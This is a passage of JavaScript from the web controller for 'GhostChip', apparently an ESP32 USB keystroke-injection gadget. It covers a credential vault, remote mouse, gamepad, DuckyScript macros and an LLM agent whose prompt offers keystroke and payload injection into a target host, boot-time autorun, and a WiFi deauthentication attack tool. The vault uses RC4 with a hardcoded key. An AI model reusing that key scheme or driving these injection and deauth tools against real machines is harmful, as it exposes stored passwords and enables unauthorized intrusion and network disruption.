  const grid = $('vaultGrid');
  if (!grid) return;
  grid.innerHTML = '<div class="fav-empty"><span class="spin"></span> Loading vault...</div>';

  try {
    try {
      await fmFetchPost('/fm/mkdir?path=%2FVault');
    } catch (e) { }

    const r = await fmFetch('/fm/list?path=%2FVault');
    const text = await r.text();
    let data;
    try { data = JSON.parse(text); } catch { data = []; }
    const items = Array.isArray(data) ? data : (data.files || data.entries || []);

    vaultEntries = [];
    items.forEach(item => {
      const isDir = item.dir === true || item.type === 'dir' || item.isDir || item.directory;
      if (!isDir) {
        const name = item.name || item.filename || '';
        if (name.endsWith('.txt')) {
          vaultEntries.push({
            name: name.replace(/\.txt$/, ''),
            path: '/Vault/' + name
          });
        }
      }
    });

    renderVaultGrid();
  } catch (e) {
    grid.innerHTML = '<div class="fav-empty">Failed to load Vault files.</div>';
  }
}

function renderVaultGrid() {
  const grid = $('vaultGrid');
  if (!grid) return;

  const query = ($('vaultSearch') ? $('vaultSearch').value : '').trim().toLowerCase();
  const filtered = vaultEntries.filter(e => e.name.toLowerCase().includes(query));

  if (!filtered.length) {
    grid.innerHTML = '<div class="fav-empty">' + (query ? 'No matching sites found.' : 'Vault is empty. Click + Add to save a password.') + '</div>';
    return;
  }

  grid.innerHTML = filtered.map(item => {
    return `<div class="fav-card tag-custom pro-ai-card" id="vault-card-${item.name}" style="padding:14px; display:flex; flex-direction:column; gap:10px; background:var(--s2); border:1px solid rgba(0,255,65,0.25); border-radius:12px;">
      <div class="fav-card-top" style="display:flex; justify-content:space-between; align-items:center;">
        <span class="fav-tag-badge tag-custom" style="display:flex; align-items:center; gap:5px; font-size:0.68rem; font-weight:700; color:var(--g);">
          <svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
          <span>CREDENTIAL</span>
        </span>
        <button class="fav-del-btn" onclick="event.stopPropagation(); deleteVaultEntry('${escHtml(item.name)}')" title="Delete" style="background:rgba(255,68,68,0.1); border:1px solid rgba(255,68,68,0.2); color:#ff4444; border-radius:6px; width:24px; height:24px; display:flex; align-items:center; justify-content:center; cursor:pointer;">
          <svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>
        </button>
      </div>
      <div class="fav-card-name" onclick="runVaultEntry('${escHtml(item.name)}')" style="cursor:pointer; font-weight:700; font-size:0.95rem; color:var(--white); font-family:var(--mono);">${escHtml(item.name)}</div>
      <div class="fav-card-meta" style="font-family:var(--mono); font-size:0.7rem; color:var(--dim);">${escHtml(item.path)}</div>
      <div style="display:flex; gap:6px; margin-top:auto; width:100%;">
        <button class="btn btn-primary" onclick="event.stopPropagation(); runVaultEntry('${escHtml(item.name)}')" style="flex:1; padding:8px 12px; font-size:0.75rem; display:flex; align-items:center; justify-content:center; gap:6px;" title="Type password via USB">
          <svg viewBox="0 0 24 24" width="13" height="13" fill="none" stroke="currentColor" stroke-width="2"><polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/></svg>
          <span>Type via USB</span>
        </button>
      </div>
    </div>`;
  }).join('');
}

function filterVaultList() {
  renderVaultGrid();
}

function showAddVaultModal() {
  $('vaultSiteName').value = '';
  $('vaultPassword').value = '';
  $('addVaultModal').style.display = 'flex';
  setTimeout(() => $('vaultSiteName') && $('vaultSiteName').focus(), 100);
}

function hideAddVaultModal() {
  $('addVaultModal').style.display = 'none';
}

async function confirmAddVault() {
  const site = $('vaultSiteName').value.trim();
  const password = $('vaultPassword').value.trim();

  if (!site) { toast('Enter a site name', 'warn'); return; }
  if (!password) { toast('Enter a password', 'warn'); return; }

  const safeSite = site.replace(/[^a-zA-Z0-9_\-]/g, '');
  if (!safeSite) { toast('Invalid site name (use letters, numbers, _ or -)', 'warn'); return; }

  const btn = $('vaultAddConfirmBtn');
  const oldText = btn.innerHTML;
  btn.innerHTML = '<span class="spin"></span> Saving…';
  btn.disabled = true;

  try {
    const content = `DELAY 500\nSTRING ${password}`;
    const encryptedContent = 'ENC:' + encryptVault(content);

    try {
      await fmFetchPost('/fm/mkdir?path=%2FVault');
    } catch (e) { }

    const uploadUrl = fmBase() + '/fm/upload?path=%2FVault';
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([encryptedContent], { type: 'text/plain' });
    const file = new File([blob], safeSite + '.txt', { type: 'text/plain' });
    const fd = new FormData();
    fd.append('file', file, safeSite + '.txt');

    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };

    await fetch(uploadUrl, opts);

    toast(`Saved /Vault/${safeSite}.txt ✓`);
    hideAddVaultModal();
    initVaultApp();
  } catch (e) {
    toast('Save failed', 'err');
  } finally {
    btn.innerHTML = oldText;
    btn.disabled = false;
  }
}
// ─── Vault Encryption Utilities ───
function rc4(key, str) {
  let s = [], j = 0, x, res = '';
  for (let i = 0; i < 256; i++) s[i] = i;
  for (let i = 0; i < 256; i++) {
    j = (j + s[i] + key.charCodeAt(i % key.length)) % 256;
    x = s[i]; s[i] = s[j]; s[j] = x;
  }
  let i = 0; j = 0;
  for (let y = 0; y < str.length; y++) {
    i = (i + 1) % 256;
    j = (j + s[i]) % 256;
    x = s[i]; s[i] = s[j]; s[j] = x;
    res += String.fromCharCode(str.charCodeAt(y) ^ s[(s[i] + s[j]) % 256]);
  }
  return res;
}

function encryptVault(text) {
  // Convert text to base64 after RC4 encryption to store safely as text
  return btoa(rc4('ghostchip@14', text));
}

function decryptVault(base64) {
  return rc4('ghostchip@14', atob(base64));
}

async function deleteVaultEntry(site) {
  if (!confirm(`Delete password for ${site}?`)) return;
  const path = `/Vault/${site}.txt`;
  try {
    await fmFetchPost('/fm/delete?path=' + encodeURIComponent(path));
    toast(`Deleted ${site} ✓`);
    initVaultApp();
  } catch (e) {
    toast(`Could not delete: ${e.message}`, 'err');
  }
}

async function runVaultEntry(site) {
  const path = `/Vault/${site}.txt`;
  toast(`Typing password for ${site}…`, 'warn', 3000);
  try {
    const r = await fmFetch('/fm/download?path=' + encodeURIComponent(path));
    const text = await r.text();
    let scriptToRun = text;
    if (text.startsWith('ENC:')) {
      const b64 = text.substring(4);
      scriptToRun = decryptVault(b64);
    }
    
    await deviceFetch('/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'duckyscript=' + encodeURIComponent(scriptToRun)
    });
    
    toast(`Password typed ✓`);
  } catch (e) {
    toast(`Typing sent. Check target.`, 'warn');
  }
}

// ─── Remote Mouse Tool ───
let mouseLastX = 0;
let mouseLastY = 0;
let mouseThrottle = null;
let mouseTapStart = 0;
let mouseTapX = 0;
let mouseTapY = 0;
let mouseMaxTouches = 0;

function initMouseApp() {
  document.querySelectorAll('.trackpad').forEach(pad => {
    if (pad.hasAttribute('data-mouse-init')) return;
    pad.setAttribute('data-mouse-init', '1');

    // --- Touch Events ---
    pad.addEventListener('touchstart', e => {
      e.preventDefault();
      mouseLastX = e.touches[0].clientX;
      mouseLastY = e.touches[0].clientY;
      if (e.touches.length === 1) {
        mouseTapX = mouseLastX;
        mouseTapY = mouseLastY;
        mouseTapStart = Date.now();
      }
      mouseMaxTouches = Math.max(mouseMaxTouches, e.touches.length);
    }, { passive: false });

    pad.addEventListener('touchmove', e => {
      e.preventDefault();
      mouseMaxTouches = Math.max(mouseMaxTouches, e.touches.length);
      if (mouseThrottle) return;
      
      const currentX = e.touches[0].clientX;
      const currentY = e.touches[0].clientY;
      
      const dx = Math.round((currentX - mouseLastX) * 1.5);
      const dy = Math.round((currentY - mouseLastY) * 1.5);
      
      mouseLastX = currentX;
      mouseLastY = currentY;

      if (e.touches.length === 2) {
        if (dy !== 0) {
          let scrollAmt = Math.round(-dy / 2);
          if (scrollAmt !== 0) {
            deviceFetch('/mouse', {
              method: 'POST',
              headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
              body: `scroll=${scrollAmt}`
            });
            mouseThrottle = setTimeout(() => { mouseThrottle = null; }, 40);
          }
        }
      } else {
        if (dx !== 0 || dy !== 0) {
          deviceFetch('/mouse', {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: `x=${dx}&y=${dy}`
          });
          mouseThrottle = setTimeout(() => { mouseThrottle = null; }, 40);
        }
      }
    }, { passive: false });
    
    pad.addEventListener('touchend', e => {
      e.preventDefault();
      if (e.touches.length === 0) {
        const duration = Date.now() - mouseTapStart;
        const dist = Math.hypot(mouseLastX - mouseTapX, mouseLastY - mouseTapY);
        
        if (duration < 250 && dist < 15) {
          if (mouseMaxTouches === 1) sendMouseClick('left');
          else if (mouseMaxTouches >= 2) sendMouseClick('right');
        }
        mouseMaxTouches = 0;
      }
    }, { passive: false });

    // --- Mouse Events for PC ---
    let isMouseDown = false;
    
    pad.addEventListener('mousedown', e => {
      e.preventDefault();
      isMouseDown = true;
      mouseLastX = e.clientX;
      mouseLastY = e.clientY;
      mouseTapX = mouseLastX;
      mouseTapY = mouseLastY;
      mouseTapStart = Date.now();
    });

    pad.addEventListener('mousemove', e => {
      e.preventDefault();
      if (!isMouseDown) return;
      if (mouseThrottle) return;
      
      const currentX = e.clientX;
      const currentY = e.clientY;
      
      const dx = Math.round((currentX - mouseLastX) * 1.5);
      const dy = Math.round((currentY - mouseLastY) * 1.5);
      
      mouseLastX = currentX;
      mouseLastY = currentY;

      if (dx !== 0 || dy !== 0) {
        deviceFetch('/mouse', {
          method: 'POST',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body: `x=${dx}&y=${dy}`
        });
        mouseThrottle = setTimeout(() => { mouseThrottle = null; }, 40);
      }
    });

    const handleMouseUp = (e) => {
      if (!isMouseDown) return;
      e.preventDefault();
      isMouseDown = false;
      const duration = Date.now() - mouseTapStart;
      const dist = Math.hypot(mouseLastX - mouseTapX, mouseLastY - mouseTapY);
      
      if (duration < 250 && dist < 15) {
        if (e.button === 2) sendMouseClick('right');
        else sendMouseClick('left');
      }
    };
    
    pad.addEventListener('mouseup', handleMouseUp);
    pad.addEventListener('mouseleave', () => isMouseDown = false);
    
    pad.addEventListener('contextmenu', e => e.preventDefault());
    
    pad.addEventListener('wheel', e => {
      e.preventDefault();
      if (mouseThrottle) return;
      let scrollAmt = Math.round(-e.deltaY / 20); // Adjust scroll speed for wheel
      if (scrollAmt !== 0) {
        deviceFetch('/mouse', {
          method: 'POST',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body: `scroll=${scrollAmt}`
        });
        mouseThrottle = setTimeout(() => { mouseThrottle = null; }, 40);
      }
    }, { passive: false });
  });
}

function sendMouseClick(btn) {
  deviceFetch('/mouse', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: `click=${btn}`
  });
  navigator.vibrate && navigator.vibrate(20);
}

function sendKeyCommand(key) {
  deviceFetch('/', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: `duckyscript=${encodeURIComponent(key)}`
  });
  navigator.vibrate && navigator.vibrate(20);
}

// ─── Virtual Gamepad App ───
let gpActive = false;
let gpThrottle = null;
let gpState = { btn: 0, x: 0, y: 0, z: 0, rz: 0, hat: 0 };
let gpStickL = null, gpBaseL = null;
let gpStickR = null, gpBaseR = null;

function initGamepadApp() {
  gpBaseL = $('gpBaseL'); gpStickL = $('gpStickL');
  gpBaseR = $('gpBaseR'); gpStickR = $('gpStickR');
  if (!gpBaseL || gpBaseL.hasAttribute('data-gp-init')) return;
  gpBaseL.setAttribute('data-gp-init', '1');
  
  function setupStick(base, stick, isLeft) {
    let activeTouchId = null;
    
    function update(cx, cy) {
      let rect = base.getBoundingClientRect();
      let centerX = rect.width / 2;
      let centerY = rect.height / 2;
      let stickWidth = stick.getBoundingClientRect().width;
      let maxRadius = (rect.width / 2) - (stickWidth / 2);

      let dx = cx - (rect.left + centerX);
      let dy = cy - (rect.top + centerY);
      let distance = Math.min(maxRadius, Math.sqrt(dx*dx + dy*dy));
      let angle = Math.atan2(dy, dx);
      
      let moveX = distance * Math.cos(angle);
      let moveY = distance * Math.sin(angle);
      
      stick.style.transform = `translate(${moveX}px, ${moveY}px)`;
      stick.classList.add('active');
      
      let valX = Math.round((moveX / maxRadius) * 127);
      let valY = Math.round((moveY / maxRadius) * 127);
      
      if (isLeft) { gpState.x = valX; gpState.y = valY; }
      else { gpState.z = valX; gpState.rz = valY; }
      sendGpUpdate();
    }
    
    function reset() {
      stick.style.transform = 'translate(0px, 0px)';
      stick.classList.remove('active');
      if (isLeft) { gpState.x = 0; gpState.y = 0; }
      else { gpState.z = 0; gpState.rz = 0; }
      activeTouchId = null;
      sendGpUpdate();
    }
    
    base.addEventListener('touchstart', e => {
      e.preventDefault();
      for (let i = 0; i < e.changedTouches.length; i++) {
        if (activeTouchId === null) {
          activeTouchId = e.changedTouches[i].identifier;
          update(e.changedTouches[i].clientX, e.changedTouches[i].clientY);
        }
      }
    }, { passive: false });
    
    base.addEventListener('touchmove', e => {
      e.preventDefault();
      for (let i = 0; i < e.changedTouches.length; i++) {
        if (e.changedTouches[i].identifier === activeTouchId) {
          update(e.changedTouches[i].clientX, e.changedTouches[i].clientY);
        }
      }
    }, { passive: false });
    
    base.addEventListener('touchend', e => {
      e.preventDefault();
      for (let i = 0; i < e.changedTouches.length; i++) {
        if (e.changedTouches[i].identifier === activeTouchId) reset();
      }
    }, { passive: false });
    
    base.addEventListener('touchcancel', e => { reset(); });
  }
  
  setupStick(gpBaseL, gpStickL, true);
  setupStick(gpBaseR, gpStickR, false);
}

function gpBtnPress(btnCode) {
  navigator.vibrate && navigator.vibrate(10);
  gpState.btn |= (1 << (btnCode - 1));
  sendGpUpdate();
}

function gpBtnRelease(btnCode) {
  gpState.btn &= ~(1 << (btnCode - 1));
  sendGpUpdate();
}

function gpDpad(hatVal) {
  if (hatVal !== 0) navigator.vibrate && navigator.vibrate(10);
  gpState.hat = hatVal;
  sendGpUpdate();
}

function sendGpUpdate() {
  if (gpThrottle) return;
  deviceFetch('/gamepad', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: `x=${gpState.x}&y=${gpState.y}&z=${gpState.z}&rz=${gpState.rz}&hat=${gpState.hat}&btn=${gpState.btn}`
  });
  gpThrottle = setTimeout(() => { gpThrottle = null; }, 40); // 25 FPS
}

// ─── Shortcuts Tool App ───
var shortcutsEntries = [];

async function initShortcutsApp() {
  const grid = $('shortcutsGrid');
  if (!grid) return;
  grid.innerHTML = '<div class="fav-empty"><span class="spin"></span> Loading shortcuts...</div>';

  try {
    try {
      await fmFetchPost('/fm/mkdir?path=%2FShortcuts');
    } catch (e) { }

    const r = await fmFetch('/fm/list?path=%2FShortcuts');
    const text = await r.text();
    let data;
    try { data = JSON.parse(text); } catch { data = []; }
    const items = Array.isArray(data) ? data : (data.files || data.entries || []);

    shortcutsEntries = [];
    items.forEach(item => {
      const isDir = item.dir === true || item.type === 'dir' || item.isDir || item.directory;
      if (!isDir) {
        const name = item.name || item.filename || '';
        if (name.endsWith('.txt')) {
          shortcutsEntries.push({
            name: name.replace(/\.txt$/, ''),
            path: '/Shortcuts/' + name
          });
        }
      }
    });

    renderShortcutsGrid();
  } catch (e) {
    grid.innerHTML = '<div class="fav-empty">Failed to load Shortcuts.</div>';
  }
}

function renderShortcutsGrid() {
  const grid = $('shortcutsGrid');
  if (!grid) return;

  const query = ($('shortcutsSearch') ? $('shortcutsSearch').value : '').trim().toLowerCase();
  const filtered = shortcutsEntries.filter(e => e.name.toLowerCase().includes(query));

  if (!filtered.length) {
    grid.innerHTML = '<div class="fav-empty">' + (query ? 'No matching shortcuts found.' : 'No shortcuts yet. Click + Add to create one.') + '</div>';
    return;
  }

  grid.innerHTML = filtered.map(item => {
    return `<div class="fav-card tag-recon pro-ai-card" id="shortcut-card-${item.name}" style="padding:14px; display:flex; flex-direction:column; gap:10px; background:var(--s2); border:1px solid rgba(0,200,255,0.25); border-radius:12px;">
      <div class="fav-card-top" style="display:flex; justify-content:space-between; align-items:center;">
        <span class="fav-tag-badge tag-recon" style="display:flex; align-items:center; gap:5px; font-size:0.68rem; font-weight:700; color:#00c8ff;">
          <svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/></svg>
          <span>SHORTCUT MACRO</span>
        </span>
        <button class="fav-del-btn" onclick="event.stopPropagation(); deleteShortcutEntry('${escHtml(item.name)}')" title="Delete" style="background:rgba(255,68,68,0.1); border:1px solid rgba(255,68,68,0.2); color:#ff4444; border-radius:6px; width:24px; height:24px; display:flex; align-items:center; justify-content:center; cursor:pointer;">
          <svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>
        </button>
      </div>
      <div class="fav-card-name" onclick="runShortcutEntry('${escHtml(item.name)}')" style="cursor:pointer; font-weight:700; font-size:0.95rem; color:var(--white); font-family:var(--mono);">${escHtml(item.name)}</div>
      <div class="fav-card-meta" style="font-family:var(--mono); font-size:0.7rem; color:var(--dim);">${escHtml(item.path)}</div>
      <div style="display:flex; gap:6px; margin-top:auto; width:100%;">
        <button class="btn btn-primary" onclick="event.stopPropagation(); runShortcutEntry('${escHtml(item.name)}')" style="flex:1; padding:8px 12px; font-size:0.75rem; background: linear-gradient(135deg, #00c8ff, #0088ff); display:flex; align-items:center; justify-center; gap:6px;" title="Execute shortcut immediately">
          <svg viewBox="0 0 24 24" width="13" height="13" fill="currentColor"><polygon points="5 3 19 12 5 21 5 3"/></svg>
          <span>Run Macro</span>
        </button>
      </div>
    </div>`;
  }).join('');
}

function filterShortcutsList() {
  renderShortcutsGrid();
}

function showAddShortcutModal() {
  $('shortcutName').value = '';
  $('shortcutScript').value = '';
  $('addShortcutModal').style.display = 'flex';
  setTimeout(() => $('shortcutName') && $('shortcutName').focus(), 100);
}

function hideAddShortcutModal() {
  $('addShortcutModal').style.display = 'none';
}

async function confirmAddShortcut() {
  const name = $('shortcutName').value.trim();
  const script = $('shortcutScript').value.trim();

  if (!name) { toast('Enter a shortcut name', 'warn'); return; }
  if (!script) { toast('Enter DuckyScript body', 'warn'); return; }

  const safeName = name.replace(/[^a-zA-Z0-9_\-]/g, '');
  if (!safeName) { toast('Invalid shortcut name (use letters, numbers, _ or -)', 'warn'); return; }

  const btn = $('shortcutAddConfirmBtn');
  const oldText = btn.innerHTML;
  btn.innerHTML = '<span class="spin"></span> Saving…';
  btn.disabled = true;

  try {
    try {
      await fmFetchPost('/fm/mkdir?path=%2FShortcuts');
    } catch (e) { }

    const uploadUrl = fmBase() + '/fm/upload?path=%2FShortcuts';
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([script], { type: 'text/plain' });
    const file = new File([blob], safeName + '.txt', { type: 'text/plain' });
    const fd = new FormData();
    fd.append('file', file, safeName + '.txt');

    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };

    await fetch(uploadUrl, opts);

    toast(`Saved /Shortcuts/${safeName}.txt ✓`);
    hideAddShortcutModal();
    initShortcutsApp();
  } catch (e) {
    toast('Save failed', 'err');
  } finally {
    btn.innerHTML = oldText;
    btn.disabled = false;
  }
}

async function deleteShortcutEntry(name) {
  if (!confirm(`Delete shortcut ${name}?`)) return;
  const path = `/Shortcuts/${name}.txt`;
  try {
    await fmFetchPost('/fm/delete?path=' + encodeURIComponent(path));
    toast(`Deleted ${name} ✓`);
    initShortcutsApp();
  } catch (e) {
    toast(`Could not delete: ${e.message}`, 'err');
  }
}

async function runShortcutEntry(name) {
  const path = `/Shortcuts/${name}.txt`;
  toast(`Running shortcut ${name}…`, 'warn', 3000);
  try {
    await fmFetchPost('/fm/run?path=' + encodeURIComponent(path));
    toast(`Shortcut executed ✓`);
  } catch (e) {
    toast(`Shortcut sent. Check device.`, 'warn');
  }
}

// ═══════════════════════════════════════════════════════════════
//  AI AGENT — Browser-native LangGraph-style ReAct Agent
//  Think → Action → Observation loop powered by OpenRouter API
// ═══════════════════════════════════════════════════════════════

let agentRunning = false;
let agentAbort = false;
let agentHistory = [];   // persists across runs within session
let agentInspectorOpen = false;
const AGENT_MODEL = 'z-ai/glm-5.3-flash';
const AGENT_ENDPOINT = 'https://openrouter.ai/api/v1/chat/completions';

// ─── System Prompt ────────────────────────────────────────────
const AGENT_SYSTEM_PROMPT = `You are GhostChip AI Agent — an autonomous HID operator for a GhostChip ESP32 device that physically injects keystrokes, manages SD card files & directories, controls WiFi, and drives an RGB LED.

## STRICT OUTPUT FORMAT — ONE STEP PER RESPONSE

You MUST output EXACTLY ONE of these two formats per response, nothing else:

FORMAT A — When you need to call a tool:
Thought: <your reasoning>
Action: <exact_tool_name>
Action Input: <tool input — stop writing here, do NOT write Observation>

FORMAT B — When you are completely done:
Thought: <final reasoning>
FINAL: <summary of what was done>

## CRITICAL RULES
1. Output ONLY Format A or Format B. NEVER write "Observation:" yourself — the system injects real results.
2. After writing "Action Input: ...", STOP immediately. Wait for the system Observation.
3. One tool call per response. No chaining multiple Actions in one response.
4. When asked to create a script and execute it:
   Step 1: Action: generate_hid_script (or write DuckyScript)
   Step 2: Action: write_file to save the DuckyScript to the SD card (e.g. /utility/notes.txt)
   Step 3: Action: run_script to execute the saved script file from the SD card (e.g. /utility/notes.txt)
5. In all generated DuckyScript payloads, ALWAYS insert DELAY 2000 after each action line.

## AVAILABLE TOOLS

generate_hid_script
  Generates DuckyScript for a task. Input: task description (e.g. "Open Spotlight on Mac and type Notes then press Enter")

execute_script
  Executes raw DuckyScript directly on target HID device immediately. Input: DuckyScript code.

run_script
  Runs an existing DuckyScript file saved on the SD card by path. Input: file path (e.g. /utility/notes.txt)

set_autorun
  Sets a specific DuckyScript payload to run automatically every time GhostChip boots.
  Input (JSON): {"content": "GUI SPACE\\nDELAY 1000\\nSTRING hello\\nENTER"}

list_files
  Lists files and folders on SD card. The agent can browse the file manager. Input: directory path (e.g. / or /utility)

read_file
  Reads contents of a file on the SD card so you can review or edit it. Input: file path (e.g. /utility/notes.txt)

write_file
  Creates or overwrites a file on the SD card (auto-creates parent directories if needed).
  Input format (JSON): {"path": "/utility/notes.txt", "content": "..."}

create_directory
  Creates a new folder on the SD card. Input: folder path (e.g. /utility)

delete_file
  Deletes a file or directory from the SD card. Input: file or folder path (e.g. /utility/notes.txt)

get_device_info
  Returns chip info, MAC, IP, firmware version. Input: none

wifi_scan
  Triggers a WiFi AP scan. Input: none

ble_scan
  Scans nearby Bluetooth Low Energy (BLE) devices & Flipper Zero devices. Input: none

wifi_connect
  Connects to a WiFi network. Input: {"ssid":"Name","password":"pass"}

neopixel_set
  Sets NeoPixel RGB color. Input: {"r":255,"g":0,"b":0} or "red"

neopixel_toggle
  Toggles NeoPixel on/off. Input: none

get_script_from_editor
  Reads the current DuckyScript from the editor tab. Input: none

send_script_to_editor
  Pushes script text into the editor tab. Input: script text

execute_keystroke
  Injects immediate HID keystroke/command directly without writing to SD card. Input: "GUI SPACE" or "CTRL ALT t" or "STRING hello"

get_execution_status
  Checks if device is currently executing a payload or idle. Input: none

deauth_monitor
  Monitors WiFi deauth attacks. Input: "start", "stop", or "get_logs"

list_shortcuts
  Lists saved payload shortcuts on SD card. Input: none

run_shortcut
  Executes a saved shortcut payload from /Shortcuts/ folder. Input: shortcut name (e.g. mac-spotlight)

generate_enhanced_prompt
  Converts a core instruction into a structured Master System Prompt using Qwen 3.6. Input: core request

mouse_move
  Moves the mouse cursor on the connected target machine.
  Input (JSON): {"x": 100, "y": 50, "relative": true}
  (Set 'relative' to true for offset movement, false for absolute coordinates)

mouse_click
  Triggers a mouse button click on the target machine.
  Input (String): "left", "right", or "middle"

toggle_mouse_jiggler
  Jiggles the mouse back and forth N times.
  Input (JSON): {"times": 10}

toggle_drunk_mouse
  Moves the mouse randomly N times.
  Input (JSON): {"times": 10}

toggle_auto_clicker
  Clicks the mouse exactly N times.
  Input (JSON): {"times": 10, "interval_ms": 50}

gamepad_control
  Sends virtual USB Gamepad commands to the target.
  Input (JSON): {"btn": 1, "x": 127, "y": -127} (Buttons are bitmask: 1=A, 2=B, 4=X, 8=Y)

media_control
  Controls media playback and volume on the target host via HID media keys.
  Input (String): "vol_up", "vol_down", "mute", "play_pause", "next_track", or "prev_track"

presentation_control
  Sends presentation/slideshow commands to the target via HID keys.
  Input (String): "next_slide", "prev_slide", or "black_screen"

active_deauth_test
  Triggers a gated active WiFi deauth stress test against a specific target.
  IMPORTANT: Always call wifi_scan FIRST to obtain the target's MAC (BSSID). The scan output includes "MAC: xx:xx:xx:xx:xx:xx" for each network.
  If target_mac is omitted, the agent will attempt to auto-resolve it via a fresh scan.
  Input (JSON): {"target_mac": "00:11:22:33:44:55", "target_ssid": "NetworkName"}

flipper_zero_alert
  Starts or stops active BLE polling specifically watching for Flipper Zero devices.
  Input (String): "start" or "stop"

vault_read
  Reads the ENCRYPTED contents of a vault file. (You cannot read plaintext).
  Input (String): key name (e.g. "github_token")

vault_write
  Encrypts and saves a credential to the vault.
  Input (JSON): {"key": "github_token", "value": "my_secret_password"}

vault_type
  Securely types a saved vault credential directly to the target host via USB HID.
  The password is automatically decrypted and injected locally; it is NEVER exposed to you (the AI) — you will never see the plaintext password.
  Input (String): key name (e.g. "github_token" or "facebook")

## EXAMPLE SCENARIO: Create script in folder & run it
User: Create a script called notes inside utility which should open notes in my mac and run it.

Thought: First I will generate the DuckyScript payload to open Notes on Mac with DELAY 2000 after each line.
Action: generate_hid_script
Action Input: Open Spotlight on Mac using Command+Space, wait 2000ms, type notes, wait 2000ms, press Enter, wait 2000ms

[System injects Observation]

Thought: Now I will create the file /utility/notes.txt on the SD card containing this DuckyScript payload.
Action: write_file
Action Input: {"path": "/utility/notes.txt", "content": "GUI SPACE\\nDELAY 2000\\nSTRING notes\\nDELAY 2000\\nENTER\\nDELAY 2000"}

[System injects Observation]

Thought: Now I will execute the script file /utility/notes.txt from the SD card on the device.
Action: run_script
Action Input: /utility/notes.txt

[System injects Observation]

Thought: The script was created at /utility/notes.txt and executed successfully.
FINAL: Successfully created /utility/notes.txt on the SD card and executed it on the target Mac.`;

// ─── Tool Implementations ─────────────────────────────────────
const agentTools = {

  async execute_script(input) {
    const script = input.trim();
    if (!script) return 'Error: no script provided';
    try {
      await deviceFetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'duckyscript=' + encodeURIComponent(script)
      });
      return `Script sent to device successfully (${script.split('\n').length} lines).\n\nScript:\n${script}`;
    } catch (e) {
      return 'Error sending script: ' + e.message;
    }
  },

  async generate_hid_script(input) {
    const keyToUse = OPENROUTER_KEY || localStorage.getItem('gc_openrouter_key') || '';
    if (!keyToUse) return 'Error: No OpenRouter API key configured. Go to Settings → OpenRouter API Key and add your key.';

    const endpoint = AGENT_ENDPOINT;
    const modelToUse = AGENT_MODEL;

    const sysPrompt = `STRICT DUCKYSCRIPT SYNTAX RULES:
1. ALL DuckyScript keywords MUST be UPPERCASE (DELAY, STRING, ENTER, GUI, CTRL, ALT, SHIFT, SPACE, etc).
2. GUI KEY RULE — CRITICAL: When GUI is used with a letter key, the letter MUST be lowercase. Examples: "GUI r" (NOT "GUI R"), "GUI x" (NOT "GUI X"), "GUI d" (NOT "GUI D"). For the Windows key with a shortcut, always use lowercase letter. NEVER write GUI followed by an uppercase letter.
3. WINDOWS KEY: Use "GUI" for the Windows/Command key. "GUI r" opens Run dialog on Windows. "GUI SPACE" opens Spotlight on Mac.
4. EXECUTING TERMINAL COMMANDS: Every shell command typed with "STRING <cmd>" MUST be followed by "ENTER" to execute it!
   Example:
   GUI r
   DELAY 2000
   STRING cmd
   DELAY 2000
   ENTER
   DELAY 2000
   STRING mkdir ducky
   DELAY 2000
   ENTER
5. Always insert DELAY 2000 after each action line.
6. Output ONLY raw executable DuckyScript code lines. DO NOT output reasoning, thinking process, preamble, or markdown.`;

    const headers = {
      'Content-Type': 'application/json',
      'Authorization': 'Bearer ' + keyToUse,
      'HTTP-Referer': window.location.href,
      'X-Title': 'GhostChip AI Agent'
    };

    try {
      const res = await fetch(endpoint, {
        method: 'POST',
        headers,
        body: JSON.stringify({
          model: modelToUse,
          messages: [
            { role: 'system', content: sysPrompt },
            { role: 'user', content: 'Generate DuckyScript for: ' + input }
          ],
          temperature: 0.6,
          top_p: 0.95,
          max_tokens: 2048
        })
      });
      if (!res.ok) {
        const err = await res.json().catch(() => ({}));
        return 'Error from OpenRouter API: ' + (err.error?.message || res.statusText);
      }
      const data = await res.json();
      let raw = (data.choices[0]?.message?.content || '').trim();
      return cleanDuckyScriptOutput(raw);
    } catch (e) {
      return 'Error generating script: ' + e.message;
    }
  },

  async get_device_info(_input) {
    try {
      const data = await deviceGet('/info');
      return JSON.stringify(data, null, 2);
    } catch (e) {
      return 'Could not fetch device info: ' + e.message;
    }
  },

  async list_files(input) {
    let path = (input || '/').trim() || '/';
    try {
      const parsed = JSON.parse(path);
      if (parsed && (parsed.path || parsed.folder)) path = parsed.path || parsed.folder;
    } catch { }
    if (!path.startsWith('/')) path = '/' + path;
    try {
      const r = await fmFetch('/fm/list?path=' + encodeURIComponent(path));
      const text = await r.text();
      let data;
      try { data = JSON.parse(text); } catch { data = null; }
